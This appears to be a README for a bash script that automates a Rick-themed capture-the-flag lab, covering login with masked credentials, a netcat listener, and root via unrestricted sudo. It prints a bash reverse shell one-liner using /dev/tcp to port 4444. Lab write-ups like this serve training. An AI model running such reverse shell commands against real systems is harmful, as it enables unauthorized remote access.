This script it's for elevate my bash script skills. So it's not something important, but you cat use it to solve the Lab.

## USAGE

```
chmod +x rick.sh
./rick.sh
```

It will ask for the victim's IP and after that it automaticaly starts the proccess. 

### Reverse Shell
You will see a path to insert the credentials. The credentials will appear on your termina.
```
Navigate to http://10.10.56.91/login.php and insert with Username and Password
R*******s
W*************b
```
At the end you will see a Netcat listener and the command that you should type for the reverse shell connection.
```
Type bash -c 'bash -i >& /dev/tcp/your IP/4444 0>&1'
```
### Root
By typing **sudo -l** the output is this
```
sudo -l
Matching Defaults entries for www-data on ip-10-10-56-91:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User www-data may run the following commands on ip-10-10-56-91:
    (ALL) NOPASSWD: ALL

```
So that's why the script will show you to type
```
Type sudo cat /root/3rd.txt
```

